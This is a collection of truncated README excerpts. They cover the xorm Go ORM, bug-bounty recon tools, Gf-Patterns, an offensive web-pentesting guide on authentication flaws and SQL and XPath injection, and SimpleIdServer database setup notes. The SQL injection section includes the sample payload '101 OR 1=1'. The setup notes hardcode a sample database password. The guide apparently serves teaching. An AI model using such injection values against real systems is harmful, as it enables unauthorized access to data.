  * Fix to add session.statement.IsForUpdate check in Session.queryRows() (#2064)
  * Expose ScanString / ScanInterface and etc (#2039)
* TESTING
  * Add test for mysql tls (#2049)
* BUILD
  * Upgrade dependencies modules (#2078)
* MISC
  * Fix oracle keyword AS (#2109)
  * Some performance optimization for get (#2043)

## [1.2.2](https://gitea.com/xorm/xorm/releases/tag/1.2.2) - 2021-08-11

* MISC
  * Move convert back to xorm.io/xorm/co...

---
### Source: xorm

## Contributing to xorm

`xorm` has a backlog of [pull requests](https://gitea.com/xorm/xorm/pulls), but contributions are still very
much welcome. You can help with patch review, submitting [bug reports](https://gitea.com/xorm/xorm/issues),
or adding new functionality. There is no formal style guide, but
please conform to the style of existing code and general Go formatting
conventions when submitting patches.

* [fork the repo](https://gitea.com/repo/fork/2038)
* [creating a pull request ](https://docs.gitea.io/en-us/pull-request/)

### Language

Since `xorm` is a world-wide open source project, please describe your issues or code changes in English as soon as possible.

### Sign your codes with comments
```
// !<your gitea.com id>! your comments

e.g.,

// !lunny! this is comments made by lunny
```

### Build xorm and test it locally

Once you write some codes on your feature branch, you could build and test locally at first. Just

```
make build
```
and
```
make test
```

The `make test` is an alias of `make test-sqlite`, it will run the tests on a sqlite database file. No extra thing needed to do except you need to cgo compile enviroment.

If you write a new test method, you could run

```
make test-sqlite#TestMyNewMethod
```

that will only run the special test method.

If you want to run another datase, you have to prepare a running database at first, and then, you could

```
TEST_MYSQL_HOST= TEST_MYSQL_CHARSET= TEST_MYSQL_DBNAME= TEST_MYSQL_USERNAME= TEST_MYSQL_PASSWORD= make test-mysql
```

or other databases:
```
TEST_MSSQL_HOST= TEST_MSSQL_DBNAME= TEST_MSSQL_USERNAME= TEST_MSSQL_PASSWORD= make test-mssql
```
```
TEST_PGSQL_HOST= TEST_PGSQL_SCHEMA= TEST_PGSQL_DBNAME= TEST_PGSQL_USERNAME= TEST_PGSQL_PASSWORD= make test-postgres
```
```
TEST_TIDB_HOST= TEST_TIDB_DBNAME= TEST_TIDB_USERNAME= TEST_TIDB_PASSWORD= make test-tidb
```

And if your branch is related with cache, you could also enable it via `TEST_CACHE_ENABLE=true`.

### Patch review

Help review exi...

---
### Source: xorm

# xorm

[中文](https://gitea.com/xorm/xorm/src/branch/master/README_CN.md)

Xorm is a simple and powerful ORM for Go.

[![Build Status](https://drone.gitea.com/api/badges/xorm/xorm/status.svg)](https://drone.gitea.com/xorm/xorm) [![](http://gocover.io/_badge/xorm.io/xorm)](https://gocover.io/xorm.io/xorm) [![](https://goreportcard.com/badge/xorm.io/xorm)](https://goreportcard.com/report/xorm.io/xorm) [![Join the chat at https://img.shields.io/discord/323460943201959939.svg](https://img.shields.io/discord/323460943201959939.svg)](https://discord.gg/HuR2CF3)

## Notice

v1.0.0 has some break changes from v0.8.2.

- Removed some non gonic function name `Id`, `Sql`, please use `ID`, `SQL` instead.
- Removed the dependent from `xorm.io/core` and moved the codes to `xorm.io/xorm/core`, `xorm.io/xorm/names`, `xorm.io/xorm/schemas` and others.
- Renamed some interface names. i.e. `core.IMapper` -> `names.Mapper`, `core.ILogger` -> `log.Logger`.

## Features

* Struct <-> Table Mapping Support
* Chainable APIs
* Transaction Support
* Both ORM and raw SQL operation Support
* Sync database schema Support
* Query Cache speed up
* Database Reverse support via [xorm.io/reverse](https://xorm.io/reverse)
* Simple cascade loading support
* Optimistic Locking support
* SQL Builder support via [xorm.io/builder](https://xorm.io/builder)
* Automatical Read/Write seperatelly
* Postgres schema support
* Context Cache support
* Support log/SQLLog context

## Drivers Support

Drivers for Go's sql package which currently support database/sql includes:

* [Mysql5.*](https://github.com/mysql/mysql-server/tree/5.7) / [Mysql8.*](https://github.com/mysql/mysql-server) / [Mariadb](https://github.com/MariaDB/server) / [Tidb](https://github.com/pingcap/tidb)
  - [github.com/go-sql-driver/mysql](https://github.com/go-sql-driver/mysql)
  - [github.com/ziutek/mymysql/godrv](https://github.com/ziutek/mymysql/godrv)

* [Postgres](https://github.com/postgres/postgres) / [Cockroach](https://github.com/cockro...

---
### Source: h4r5h1t_webcopilot

<h1 align="center"><a href="https://github.com/h4r5h1t/webcopilot/">WebCopilot</a></h1>
<h4 align="center">An automation tool that enumerate subdomains then filters out xss, sqli, open redirect, lfi, ssrf and rce parameters and then scans for vulnerabilities.</h4>

<p align="center">
<a href="https://twitter.com/h4r5h1t_hrs"><img src="https://img.shields.io/twitter/follow/h4r5h1t_hrs?style=social"></a>
<a href="https://github.com/h4r5h1t?tab=followers"><img src="https://img.shields.io/github/followers/h4r5h1t?style=social"></a>
<a href="https://github.com/h4r5h1t/webcopilot/issues"><img src="https://img.shields.io/badge/contributions-welcome-brightgreen.svg?style=flat"></a>
<a href="https://github.com/h4r5h1t/webcopilot/blob/master/LICENSE"><img src="https://img.shields.io/badge/License-MIT-yellow.svg"></a>
<a href="#"><img src="https://img.shields.io/badge/Made%20with-Bash-1f425f.svg"></a>
<a href="#"><img src="https://madewithlove.org.in/badge.svg"></a>
</p>

<p align="center">
  <a href="#features">Features</a> •
  <a href="#installing-webCopilot">Installation</a> •
  <a href="#usage">Usage</a> •
  <a href="#running-webcopilot">WebCopilot</a> •
  <a href="#tools-used">Tools Used</a> •
  <a href="#acknowledgement">Acknowledgement</a>
</p>

---

**WebCopilot** is an automation tool designed to enumerate subdomains of the target and detect bugs using different open-source tools.

The script first enumerate all the subdomains of the given target domain using assetfinder, sublister, subfinder, amass, findomain, hackertarget, riddler and crt then do active subdomain enumeration using gobuster from SecLists wordlist then filters out all the live subdomains using dnsx then it extract titles of the subdomains using httpx & scans for subdomain takeover using subjack. Then it uses gau/gauplus, waybackurls, or waymore to crawl all the endpoints of the given subdomains then it use gf patterns to filters out xss, lfi, ssrf, sqli, open redirect & rce parameters from that given ...

---
### Source: blackhatethicalhacking_fetchmeurls

# fetchmeurls by BHEH 


<p align="center">
<a href="https://www.blackhatethicalhacking.com"><img src="https://www.blackhatethicalhacking.com/wp-content/uploads/2022/06/BHEH_logo.png" width="300px" alt="BHEH"></a>
</p>

<p align="center">
A very powerful yet quick Recon Tool written by Black Hat Ethical Hacking
</p>

# Description

**FetchmeURLs** is a Powerful Recon Tool written by Chris 'SaintDruG' Abou-Chabké from Black Hat Ethical Hacking, designed for Bug Bounty Hunters to quickly fetch URLs for multiple domains as part of a small or large scope actively and passively. It uses **Waybackurls** and **GoBuster** to fetch URLs, combining both powers Active / Passive and then pipes the results after saving them into a new file probing each one using **httpx**. It will also display the status and progress such as how many URLs it found before and after the probing is done so that the user is aware what sort of attack vectors they can use after the Recon has been done.

### **Double Action: Passive and Active combined and Probed**

![Looks like it's Recon time!](https://github.com/blackhatethicalhacking/fetchmeurls/assets/13942386/cfaab7b8-8d85-4316-a354-562031ca703b)


The idea is, you need to perform this once, then after you have the final URLs, you can use things like gf patterns from the URLs you fetched, to plan your next attack vectors. For examples you can use cariddi to find secrets, Nuclei on specific templates, Dalfox to find XSS Injection, SQLMap to find SQLi Injections, SSRF, Open Redirect, Website screenshots or just manual exploration.

Because it allows you to choose a custom wordlist, you have the flexibility to choose small, medium or big wordlists for the active fuzzing part with Gobuster, as this takes time but gets you more results than passive, you control the time because you provide the wordlist according to your needs. Can work well with SecLists too.

Recon is the most important part, if you want to one-line all that so you can then focus on ...

---
### Source: 1ndianl33t_Gf-Patterns

# Gf-Patterns V 1.9

## [GF](https://github.com/tomnomnom/gf) By [![Twitter](https://img.shields.io/badge/twitter-@TomNomNom-blue.svg)](https://twitter.com/TomNomNom) 

A wrapper around grep, to help you grep for things 

# installation

[Go Path Setup](https://github.com/golang/go/wiki/SettingGOPATH)

If you've got Go installed and configured you can install `waybackurls & Gf` with:

```bash 
go install github.com/tomnomnom/waybackurls@latest
```
Now download the gf tool for go lang 17 (that is go1.17) and may be above
```bash
go install github.com/tomnomnom/gf@latest
```
Or download the gf tool for go lang 16 (that is go1.16) and below
```bash
go get -u github.com/tomnomnom/gf
```
If you've installed using `go install`, you can enable auto-completion to your `.bashrc` like this:

```bash
 echo 'source $GOPATH/pkg/mod/github.com/tomnomnom/gf@v0.0.0-20200618134122-dcd4c361f9f5/gf-completion.bash' >> ~/.bashrc
```
If you've installed using `go get`, you can enable auto-completion to your `.bashrc` like this:

```bash
 echo 'source $GOPATH/src/github.com/tomnomnom/gf/gf-completion.bash' >> ~/.bashrc
```
Note that you'll have to restart your terminal, or run `source ~/.bashrc` for the changes to
take effect.

To get started quickly, you can copy the example pattern files to `~/.gf` like this:
```bash
 mkdir .gf
```
If you've installed using `go install`, you can copy the example pattern files to `~/.gf` like this:
```bash
 cp -r $GOPATH/pkg/mod/github.com/tomnomnom/gf@v0.0.0-20200618134122-dcd4c361f9f5/examples ~/.gf
```
If you've installed using `go get`, you can copy the example pattern files to `~/.gf` like this:
```bash
cp -r $GOPATH/src/github.com/tomnomnom/gf/examples ~/.gf
```
**MY Gf Patterns installation**
```bash
 git clone https://github.com/1ndianl33t/Gf-Patterns
```

To get started quickly, you can copy the example pattern files to `~/.gf` like this:
```bash
 mkdir .gf
```
```bash
 mv ~/Gf-Patterns/*.json ~/.gf
```
**Use example**
```bash

 cat subdomains....

---
### Source: InfoSecWarrior_Offensive-Pentesting-Web

# Web-Application-Pentest

Web Application Penetration testing is the process of using penetration testing techniques on a web application to detect its vulnerabilities.
It is similar to a penetration test and aims to break into the web application using any penetration attacks or threats.

Web Application Penetration testing works by using manual or automated penetration tests to identify any vulnerability, security flaws or threats in a web application. The tests involve using/implementing any of the known malicious penetration attacks on the application.


## Following Steps we need to perform for Penetration Testing:


- [Recon Phase](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Recon%20Phase/README.MD)
- [Injections](https://github.com/armourinfosec/Offensive-Pentesting-Web/tree/main/Injections)
  - [X-PATH Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/XPATH%20INJECTION/README.md)
  - [Server Side Code Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Server%20Side%20Code%20Injection/README.md)
  - [Server Side Template Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Server%20Side%20Template%20Injection/README.md)
  - [OS-Command Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/tree/main/Injections/OS-command%20Injection)
  - [SQL-Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Sql-Injection/README.md)
  - [LDAP-Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/LDAP-Injection/README.md)

  - [CodeInjection](https://github.com/oye-ujjwal/Offensive-Pentesting-Web/blob/main/Injections/Code%20Injection/Code%20Injection.md)



  - [HTTP Host Header Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/HTTP%20Host%20header%20injeciton/README.md)
  - [HTML Injection](https://github.com/...

---
### Source: Broken Authentication

# Broken authentication

Broken authentication refers to anything that lets someone log in to an account they’re not supposed to have access to. It means that there are vulnerabilities present in a particular website or application that lets an attacker sidestep the standard security measures in order to gain unauthorized entry. Basically, they are trying to log into a victim’s account like normal, with all the regular capabilities and functionality. Since they are impersonating the user, they can perform actions under the guise of their identity and may be able to view sensitive personal and financial information, as well.

<h3>Broken authentication has two different types of Vulnerabilities – </h3>
<ol>
  <li><a href=#session-management-vulnerabilities>Session Management Vulnerabilities</a></li>
  <li><a href=#credential-management-vulnerabilities>Credential Management Vulnerabilities</a> </li>
 </ol>
 
 # Session Management Vulnerabilities
 
  <p>In Session Management Vulnerabilities a session ID is created and assigned to a user whenever they log in to a site. The session ID is used to track what the user does and helps the site respond to the user’s actions.<br>
  <br>
  If an attacker can get a hold of a user’s session ID while they are logged in, then that is essentially as good as having their password. They can use the stolen session ID to impersonate the user and perform actions within the website. The image below illustrates how a session hijacking attack works:
  </p>
  
  ![image](https://user-images.githubusercontent.com/94695985/161239872-ddc527a0-08c5-4cbb-a330-1f669ace1ef8.png)
  
 
 # Credential Management Vulnerabilities
 
   <p>
  The theft of usernames and passwords is the first thing that usually comes to mind when we think of attackers gaining unauthorized access to an application. Proper credential management is critical for the users of any system, and applications themselves must take all possible precautions when dealing with passwords and...

---
### Source: Injections

# Injection Attack

An injection attack is a malicious code injected in the network which fetched all the information from the database to the attacker. This attack type is considered a major problem in web security. SQL Injection flaws are introduced when software developers create dynamic database queries that include user-supplied input.

Injections are amongst the oldest and most dangerous attacks aimed at web applications and can lead to data theft, data loss, loss of data integrity, denial of service, as well as full system compromise. The primary reason for injection vulnerabilities is usually insufficient user input validation.

# Types of Injection Attacks

   - [Code injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Code%20Injection/README.MD)
   - [CRLF injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/CRLF%20Injection/README.md)
   - [Cross-site Scripting (XSS)](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Cross%20Site%20Scripting%20(XSS)/README.md)
   - [Email Header Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Email%20Header%20Injection/README.md)
   - [Host Header Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/HTTP%20Host%20header%20injeciton/README.md)
   - [LDAP Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/LDAP-Injection/README.md)
   - [OS Command Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/OS-command%20Injection/README.md)
   - [SQL Injection (SQLi)](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/Sql-Injection/README.md)
   - [XPath injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/Injections/XPATH%20INJECTION/README.md)
   - [HTML Injection](https://github.com/armourinfosec/Offensive-Pentesting-Web/blob/main/I...

---
### Source: Sql-Injection

# SQL Injection
  
An injection attack is a malicious code injected in the network which fetched all the information from the database to the attacker. This attack type is considered a major problem in web security. SQL Injection flaws are introduced when software developers create dynamic database queries that include user-supplied input.

Injections are amongst the oldest and most dangerous attacks aimed at web applications and can lead to data theft, data loss, loss of data integrity, denial of service, as well as full system compromise. The primary reason for injection vulnerabilities is usually insufficient user input validation.

## Impact

Injection is an attacker’s attempt to send data to an application in a way that will change the meaning of commands being sent to an interpreter. For example, the most common example is SQL injection, where an attacker sends “101 OR 1=1” instead of just “101”. When included in a SQL query, this data changes the meaning to return ALL records instead of just one. There are lots of interpreters in the typical web environment, such as SQL, LDAP, Operating System, XPath, XQuery, Expression Language, and many more. Anything with a “command interface” that combines data into a command is susceptible.

![sql-injection](https://user-images.githubusercontent.com/86349153/157223835-1f3b3d2f-df17-4478-ae96-cf812106a876.svg)

       
# Type of SQL Injection   
  
  SQL injections typically fall under three categories: In-band SQLi (Classic), Inferential SQLi (Blind) and Out-of-band SQLi. You can classify SQL injections types based on the methods they use to access backend data and their damage potential.
    
   SQL Injection can be classified into three major categories – In-band SQLi, Inferential SQLi and Out-of-band SQLi.  
 
 
 
   # 1. In-band SQL Injection (Classic SQL Injection)
   The attacker uses the same channel of communication to launch their attacks and to gather their results. In-band SQL Injection simplicity and efficien...

---
### Source: XPATH INJECTION

# XPATH INJECTION
## First, we must know what is XPath injection attack?
XPath injection attack is like the SQL injection attack in which the website uses user-given information to generate an XPath that will query from XML data. If the website is vulnerable to XPath injection, then we can send our malformed information into the website and access the data or file which normally may not be accessed. We can also see how the XML data is structured. 

## What is an XML query or XPath?
when we need to access the XML data, we need to send a query to the database which is done with the help of XPath. It is a type of simple descriptive statement that allows the XML query to locate a piece of information. XPath is a standard language; its notation/syntax is always implementation-independent, which means the attack may be automated. There are no different dialects as it takes place in requests to the SQL databases. There are no access level permissions, and it is possible to refer to almost any part of an XML document, unlike SQL which allows restrictions on databases, tables, or columns.

- [XPath Injection](#XPath-Injection)
  - [Types of XPath Injection](#Types-of-XPath-Injection)
    - [1. Simple XPath Injection](#Simple-XPath-Injection)
    - [2. Blind XPath Injection](#Blind-XPath-Injection)
      - [Boolinezation](#Boolinezation)
      - [XML Crawling](#XML-Crawling)
  
  - [Payloads for XPath Injection](#Payloads-for-XPath-Injection)
    - [Blind Exploitation](#Blind-Exploitation)  
      - [1. Size of a string](#Size-of-a-string)
      - [2. Extract a character](#Extract-a-character)
      - [3. Out Of Band Exploitation](#Out-Of-Band-Exploitation)
  - [Tools for XPath Injection](#Tools-for-xpath-injection)
    
## XPath Injection
Suppose there is a website that is using the XML data to access the user information and below is the query for the authentication of the user.

`<?xml version="1.0" encoding="utf-8"?> 
<Employees> 
 <Employee ID="1"> 
 <Name>Sam</Name> 
 <...

---
### Source: IdServerLogging

Sqlserver :  

Launch docker instance : docker run -e "ACCEPT_EULA=Y" -e "MSSQL_SA_PASSWORD=tJWBx3ccNJ6dyp1wxoA99qqQ" -p 1433:1433 --name sqlserver -d mcr.microsoft.com/mssql/server:latest

Configuration :

"StorageConfiguration": {
  "Type": "SQLSERVER",
  "ConnectionString": "Server=localhost,1433;Database=IdServer;User Id=sa;Password=tJWBx3ccNJ6dyp1wxoA99qqQ;TrustServerCertificate=True;"
}

Postgre :

Launch docker instance : docker run -e "POSTGRES_USER=admin" -e "POSTGRES_PASSWORD=tJWBx3ccNJ6dyp1wxoA99qqQ" -e "POSTGRES_DB=mydatabase" -p 5432:5432 --name postgres -d postgres:latest

Configuration :

"StorageConfiguration": {
  "Type": "POSTGRE",
  "ConnectionString": "Host=localhost;Port=5432;Database=mydatabase;Username=admin;Password=tJWBx3ccNJ6dyp1wxoA99qqQ"
}


Mysql :

Launch docker instance : docker run -e "MYSQL_ROOT_PASSWORD=tJWBx3ccNJ6dyp1wxoA99qqQ" -e "MYSQL_DATABASE=mydatabase" -e "MYSQL_USER=admin" -e "MYSQL_PASSWORD=tJWBx3ccNJ6dyp1wxoA99qqQ" -p 3306:3306 --name mysql -d mysql:latest

Configuration : 

"StorageConfiguration": {
  "Type": "MYSQL",
  "ConnectionString": "server=localhost;port=3306;database=mydatabase;user=admin;password=tJWBx3ccNJ6dyp1wxoA99qqQ"
}

Sqlite :

"StorageConfiguration": {
  "Type": "SQLITE",
  "ConnectionString": "Data Source=Sid.db"
}

Connect to docker instance (SQLSERVER): 

/opt/mssql-tools18/bin
./sqlcmd -S localhost -U sa -P tJWBx3ccNJ6dyp1wxoA99qqQ -C

Install redis :

docker run -d --name redis-server -p 6379:6379 redis
docker exec -it redis-server redis-cli...

---
### Source: persistence

# Configuring Entity Framework Core for Different Databases

Entity Framework is an object-relational mapper (ORM) that simplifies database operations and management. 
By integrating EF with your SCIM project, you can ensure that identity and directory data is persisted in your chosen database system. Each supported database has its own NuGet package containing migration files that help set up the database schema. With a few configuration tweaks in your `Program.cs` file, you can quickly change your database backend to suit your deployment needs.

## SQL Server Configuration

[Source code](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/ScimSqlserver)

To configure SQL Server, install the NuGet package `SimpleIdServer.Scim.SqlServerMigrations`. 

```batch title="cmd.exe"
dotnet add package SimpleIdServer.Scim.SqlServerMigrations
```

Once installed, modify your `Program.cs` file to include the necessary setup. 
This involves calling the `UseEfStore` method and configuring the connection string along with EF’s SQL Server provider.

Here’s an example configuration for SQL Server:

```csharp  title="Program.cs"
var builder = WebApplication.CreateBuilder(args);
const string connectionString = "";
builder.Services.AddScim()
    .UseEfStore((db) =>
    {
        db.UseSqlServer(connectionString, o =>
        {
            o.MigrationsAssembly("SimpleIdServer.Scim.SqlServerMigrations");
            o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
        });
    });
var app = builder.Build();
app.UseScim();
app.Run();
```

This setup instructs Entity Framework to use SQL Server as the database engine, points to the migrations assembly, and sets the query splitting behavior to help optimize performance.

## PostgreSQL Configuration

[Source code](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/ScimPostgresql)

For those wishing to use PostgreSQL, the process is very similar. Install the NuGet package `SimpleIdServer.S...

---
### Source: persistence

# Configuring Entity Framework Core for Different Databases

Entity Framework Core is used here for data storage. For each type of database, there is a corresponding NuGet package that contains migration files used to create tables in the target database.

## SQL Server

[Source code](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/IdserverSqlServer)

To configure SQL Server, install the NuGet package:

```batch title="cmd.exe"
dotnet add package SimpleIdServer.IdServer.SqlServerMigrations
```

Then, in the `Program.cs` file, add the following lines:

```csharp  title="Program.cs"
const string connectionString = "";
...
.AddDeveloperSigningCredential()
.UseEfStore(e =>
{
    e.UseSqlServer(connectionString, o =>
    {
        o.MigrationsAssembly("SimpleIdServer.IdServer.SqlServerMigrations");
        o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
    });
}, e =>
{
    e.UseSqlServer(connectionString, o =>
    {
        o.MigrationsAssembly("SimpleIdServer.IdServer.SqlServerMigrations");
        o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
    });
})
```

## PostgreSQL

[Source code](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/IdserverPostgre)

To configure PostgreSQL, install the NuGet package:

```batch title="cmd.exe"
dotnet add package SimpleIdServer.IdServer.PostgreMigrations
```

Then, in the `Program.cs` file, add the following lines:

```csharp  title="Program.cs"
const string connectionString = "";
...
.AddDeveloperSigningCredential()
.UseEfStore(e =>
{
    e.UseNpgsql(connectionString, o =>
    {
        o.MigrationsAssembly("SimpleIdServer.IdServer.PostgreMigrations");
        o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
    });
}, e =>
{
    e.UseNpgsql(connectionString, o =>
    {
        o.MigrationsAssembly("SimpleIdServer.IdServer.PostgreMigrations");
        o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
    });
})
```

## MySQL

[So...

---
### Source: developer

# Identity Server

## Nuget Packages

| Name                         | Description                            |
| ---------------------------- | -------------------------------------- |
| SimpleIdServer.IdServer      | Identity Server (OPENID)               |
| SimpleIdServer.IdServer.Pwd  | Login / Password authentication module |
| SimpleIdServer.Configuration | Manage the configuration               |

## Quick Start

Open a command prompt and execute the following commands to create the directory structure for the solution.

```
mkdir IdentityService
cd IdentityService
mkdir src
dotnet new sln -n IdentityService
```

Create a web project named IdentityService and install the  `SimpleIdServer.IdServer`,  `SimpleIdServer.IdServer.Pwd`, `SimpleIdServer.Configuration` Nuget packages.

```
cd src
dotnet new web -n IdentityService
cd IdentityService
dotnet add package SimpleIdServer.IdServer
dotnet add package SimpleIdServer.IdServer.Pwd
dotnet add package SimpleIdServer.Configuration
```

Add the `IdentityService` project to your Visual Studio solution.

```
cd ..\..
dotnet sln add ./src/IdentityService/IdentityService.csproj
```

Open the Visual Studio Solution, add a `DefaultConfiguration.cs` file, and copy the following content. 
This class contains the default Scopes, Clients, Users, and Realms.

```
public class DefaultConfiguration
{
    public static Scope CredentialTemplates = new Scope
    {
        Id = Guid.NewGuid().ToString(),
        Type = ScopeTypes.APIRESOURCE,
        Name = "credential_templates",
        Realms = new List<SimpleIdServer.IdServer.Domains.Realm>
        {
            SimpleIdServer.IdServer.Constants.StandardRealms.Master
        },
        Protocol = ScopeProtocols.OAUTH,
        IsExposedInConfigurationEdp = true,
        CreateDateTime = DateTime.UtcNow,
        UpdateDateTime = DateTime.UtcNow
    };

    public static ICollection<Scope> Scopes => new List<Scope>
    {
        SimpleIdServer.IdServer.Constants.StandardScopes.Ope...

---
### Source: persistence

# Configuring Entity Framework Core for Different Databases

Entity Framework is an object-relational mapper (ORM) that simplifies database operations and management. 
By integrating EF with your SCIM project, you can ensure that identity and directory data is persisted in your chosen database system. Each supported database has its own NuGet package containing migration files that help set up the database schema. With a few configuration tweaks in your `Program.cs` file, you can quickly change your database backend to suit your deployment needs.

## SQL Server Configuration

[Source code](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/ScimSqlserver)

To configure SQL Server, install the NuGet package `SimpleIdServer.Scim.SqlServerMigrations`. 

```batch title="cmd.exe"
dotnet add package SimpleIdServer.Scim.SqlServerMigrations
```

Once installed, modify your `Program.cs` file to include the necessary setup. 
This involves calling the `UseEfStore` method and configuring the connection string along with EF’s SQL Server provider.

Here’s an example configuration for SQL Server:

```csharp  title="Program.cs"
var builder = WebApplication.CreateBuilder(args);
const string connectionString = "";
builder.Services.AddScim()
    .UseEfStore((db) =>
    {
        db.UseSqlServer(connectionString, o =>
        {
            o.MigrationsAssembly("SimpleIdServer.Scim.SqlServerMigrations");
            o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
        });
    });
var app = builder.Build();
app.UseScim();
app.Run();
```

This setup instructs Entity Framework to use SQL Server as the database engine, points to the migrations assembly, and sets the query splitting behavior to help optimize performance.

## PostgreSQL Configuration

[Source code](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/ScimPostgresql)

For those wishing to use PostgreSQL, the process is very similar. Install the NuGet package `SimpleIdServer.S...

---
### Source: persistence

# Configuring Entity Framework Core for Different Databases

Entity Framework Core is used here for data storage. For each type of database, there is a corresponding NuGet package that contains migration files used to create tables in the target database.

## SQL Server

[Source code](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/IdserverSqlServer)

To configure SQL Server, install the NuGet package:

```batch title="cmd.exe"
dotnet add package SimpleIdServer.IdServer.SqlServerMigrations
```

Then, in the `Program.cs` file, add the following lines:

```csharp  title="Program.cs"
const string connectionString = "";
...
.AddDeveloperSigningCredential()
.UseEfStore(e =>
{
    e.UseSqlServer(connectionString, o =>
    {
        o.MigrationsAssembly("SimpleIdServer.IdServer.SqlServerMigrations");
        o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
    });
}, e =>
{
    e.UseSqlServer(connectionString, o =>
    {
        o.MigrationsAssembly("SidFormBuilder.SqlServerMigrations");
        o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
    });
})
```

## PostgreSQL

[Source code](https://github.com/simpleidserver/SimpleIdServer/tree/master/samples/IdserverPostgre)

To configure PostgreSQL, install the NuGet package:

```batch title="cmd.exe"
dotnet add package SimpleIdServer.IdServer.PostgreMigrations
```

Then, in the `Program.cs` file, add the following lines:

```csharp  title="Program.cs"
const string connectionString = "";
...
.AddDeveloperSigningCredential()
.UseEfStore(e =>
{
    e.UseNpgsql(connectionString, o =>
    {
        o.MigrationsAssembly("SimpleIdServer.IdServer.PostgreMigrations");
        o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
    });
}, e =>
{
    e.UseNpgsql(connectionString, o =>
    {
        o.MigrationsAssembly("SidFormBuilder.PostgreMigrations");
        o.UseQuerySplittingBehavior(QuerySplittingBehavior.SplitQuery);
    });
})
```

## MySQL

[Source code](https:/...
